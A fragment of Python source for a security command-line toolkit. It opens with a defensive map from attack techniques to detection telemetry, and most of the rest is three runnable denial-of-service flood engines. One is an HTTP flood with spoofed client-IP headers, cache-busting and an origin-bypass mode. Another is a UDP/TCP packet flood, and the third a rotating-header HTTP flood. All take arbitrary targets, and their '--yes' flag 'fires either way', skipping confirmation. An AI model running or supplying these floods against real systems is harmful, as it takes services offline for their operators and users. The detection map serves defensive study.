    "exfil-dns": ("Sysmon 22 (DnsQuery) · DNS server logs · Zeek dns.log · "
                  "high-entropy labels"),
    "exfil-http": ("Proxy CONNECT logs · Sysmon 3 · Zeek http.log · "
                   "TLS SNI + JA3 fingerprint"),
    "ransomware": ("Sysmon 11 (FileCreate) · 23/26 (FileDelete) · "
                   "Security 4663 mass writes · canary file trip"),
    "uac-bypass": ("Security 4688 (elevated child) · Sysmon 1 · "
                   "Microsoft-Windows-UAC/Operational"),
    "dll-hijack": ("Sysmon 7 (ImageLoad) from writable path · "
                   "Sysmon 11 in the search-order directory"),
    "c2-beacon": ("Sysmon 3 · Zeek conn.log periodicity · "
                  "proxy beacon interval/jitter scoring"),
}


@register("detect2shell", "vuln", "map a technique to the telemetry that catches it",
          "szn detect2shell [technique] [--list]")
def cmd_detect2shell(argv):
    p = _parser("detect2shell", "Show the detection surface for a technique, or list the map.")
    p.add_argument("technique", nargs="?")
    p.add_argument("--list", action="store_true")
    a = p.parse_args(argv)
    if a.list or not a.technique:
        for name in TELEMETRY:
            print(f"  {style(name.ljust(24), PURPLE)}")
        print(style(f"  {len(TELEMETRY)} technique(s)", DIM, GREY))
        return 0
    key = a.technique.lower()
    match = next((k for k in TELEMETRY if key in k or k in key), None)
    if not match:
        log("err", f"no mapping for {a.technique!r} — try --list")
        return 1
    print(style(f"  {match}", BOLD, PURPLE))
    for item in TELEMETRY[match].split(" · "):
        print(f"  {style('·', CYAN)} {item}")
    return 0


# ======================================================== load engines =====

def _flood(target: str, threads: int, duration: float, make_request, workers: int):
    import threading
    stop = time.time() + duration
    stats = {"ok": 0, "err": 0, "bytes": 0}
    lock = threading.Lock()

    def worker():
        local_ok = local_err = local_bytes = 0
        while time.time() < stop:
            status, size = make_request()
            if status and status < 500:
                local_ok += 1
            else:
                local_err += 1
            local_bytes += size
        with lock:
            stats["ok"] += local_ok
            stats["err"] += local_err
            stats["bytes"] += local_bytes

    started = time.time()
    pool = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    for t in pool:
        t.start()
    for t in pool:
        t.join()
    elapsed = time.time() - started
    return stats, elapsed


def _flood_report(label: str, target: str, stats: dict, elapsed: float, threads: int) -> None:
    total = stats["ok"] + stats["err"]
    print(style(f"  {label}  {target}", PURPLE))
    print(style(f"  {threads} threads / {elapsed:.1f}s", DIM, GREY))
    print_table([("requests", str(total)),
                 ("ok", str(stats["ok"])),
                 ("errors", str(stats["err"])),
                 ("req/s", f"{total / max(elapsed, 1e-9):.0f}"),
                 ("Mbit/s", f"{stats['bytes'] * 8 / max(elapsed, 1e-9) / 1e6:.1f}")],
                ("metric", "value"))


@register("mhddos", "vuln", "layer-7 load engine (MHDDoS-style methods)",
          "szn mhddos <url> --method GET --threads 50 --time 30")
def cmd_mhddos(argv):
    p = _parser("mhddos", "Layer-7 request flood with per-request header variation.")
    p.add_argument("url")
    p.add_argument("--method", type=lambda s: s.upper(), default="GET",
                   choices=("GET", "POST", "POSTJSON", "HEAD", "OVH", "STRESS", "BYPASS"),
                   help="request method; lower case is accepted too")
    p.add_argument("--threads", "--workers", dest="threads", type=int, default=50)
    p.add_argument("--time", "--seconds", dest="duration", type=float, default=30.0)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)
    url = norm_url(a.url)

    def one() -> tuple[int, int]:
        headers = {"User-Agent": random.choice(USER_AGENTS),
                   "X-Forwarded-For": ".".join(str(random.randint(1, 254)) for _ in range(4)),
                   "X-Real-IP": ".".join(str(random.randint(1, 254)) for _ in range(4)),
                   "Accept": "*/*", "Connection": "close"}
        if a.method in ("POST", "POSTJSON"):
            body = json.dumps({"id": rand_token(12), "n": random.randint(0, 1 << 30)})
            headers["Content-Type"] = "application/json"
            r = req(url, "POST", body, headers, timeout=6, follow=False)
        elif a.method == "HEAD":
            r = req(url, "HEAD", headers=headers, timeout=6, follow=False)
        elif a.method == "OVH":
            headers["X-Forwarded-Host"] = url
            r = req(url, "GET", headers=headers, timeout=6, follow=False)
        elif a.method == "STRESS":
            r = req(url + ("&" if "?" in url else "?") + rand_token(8) + "=" + rand_token(16),
                    "GET", headers=headers, timeout=6, follow=False)
        elif a.method == "BYPASS":
            headers["X-Originating-IP"] = "127.0.0.1"
            headers["X-Remote-Addr"] = "127.0.0.1"
            r = req(url, "GET", headers=headers, timeout=6, follow=False)
        else:
            r = req(url, "GET", headers=headers, timeout=6, follow=False)
        return r.status, r.size()

    stats, elapsed = _flood(url, a.threads, a.duration, one, a.threads)
    _flood_report("mhddos/" + a.method, url, stats, elapsed, a.threads)
    return 0


@register("saddam", "vuln", "layer-4 load engine (UDP / TCP connect)",
          "szn saddam <host:port> --proto udp --threads 50 --time 20")
def cmd_saddam(argv):
    p = _parser("saddam", "UDP datagram or TCP connect flood against a lab endpoint.")
    p.add_argument("target")
    p.add_argument("--proto", choices=("udp", "tcp"), default="udp")
    p.add_argument("--threads", "--workers", dest="threads", type=int, default=50)
    p.add_argument("--time", "--seconds", dest="duration", type=float, default=20.0)
    p.add_argument("--size", type=int, default=1024)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)
    if ":" not in a.target:
        log("err", "target must be host:port")
        return 2
    host, _, port_text = a.target.rpartition(":")
    port = int(port_text)
    blob = os.urandom(max(16, a.size))

    def one() -> tuple[int, int]:
        if a.proto == "udp":
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                sock.sendto(blob, (host, port))
                return 200, len(blob)
            except Exception:
                return 0, 0
            finally:
                sock.close()
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(2)
        try:
            sock.connect((host, port))
            sock.sendall(blob)
            return 200, len(blob)
        except Exception:
            return 0, 0
        finally:
            sock.close()

    stats, elapsed = _flood(a.target, a.threads, a.duration, one, a.threads)
    _flood_report("saddam/" + a.proto, a.target, stats, elapsed, a.threads)
    return 0


@register("ha3k", "vuln", "HTTP flood with rotating identity headers",
          "szn ha3k <url> --threads 40 --time 30")
def cmd_ha3k(argv):
    p = _parser("ha3k", "Randomised-header HTTP flood to exercise edge rate logic.")
    p.add_argument("url")
    p.add_argument("--threads", "--workers", dest="threads", type=int, default=40)
    p.add_argument("--time", "--seconds", dest="duration", type=float, default=30.0)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)
    url = norm_url(a.url)

    def one() -> tuple[int, int]:
        headers = {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": random.choice(("*/*", "text/html", "application/json")),
            "Accept-Language": random.choice(("en-US,en;q=0.9", "de-DE,de;q=0.8", "fr-FR,fr;q=0.7")),
            "Referer": f"https://{rand_token(6)}.example/{rand_token(5)}",
            "X-Forwarded-For": ".".join(str(random.randint(1, 254)) for _ in range(4)),
            "Cache-Control": random.choice(("no-cache", "max-age=0", "no-store")),
        }
        r = req(url, "GET", headers=headers, timeout=6, follow=False)
        return r.status, r.size()

    stats, elapsed = _flood(url, a.threads, a.duration, one, a.threads)
    _flood_report("ha3k", url, stats, elapsed, a.threads)
    return 0
